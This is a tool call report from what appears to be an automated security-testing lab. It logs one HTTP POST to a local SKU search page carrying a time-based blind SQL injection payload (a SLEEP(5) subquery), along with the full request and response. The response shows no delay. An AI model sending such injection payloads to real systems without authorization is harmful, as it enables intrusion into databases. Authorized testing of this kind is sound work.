# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-5
- **Identifier**: probe_sku_search_sqli_blind
- **Call ID**: 3EedGVjwRcGZscDlDTvelM4SnGF

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: 'search=test'' AND (SELECT * FROM (SELECT(SLEEP(5)))a)-- '
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (327 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 74
Content-Type: application/x-www-form-urlencoded

search=test%27+AND+%28SELECT+%2A+FROM+%28SELECT%28SLEEP%285%29%29%29a%29--
[info] remote 127.0.0.1:8081 is open
[info] dns: 164ns, connect: 219.399µs, server: 27.924073ms, total: 28.819078ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:327] saved to /home/djx/yakit-projects/temp/http-request-4025769218.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-1878228428.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Thu, 04 Jun 2026 03:14:33 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
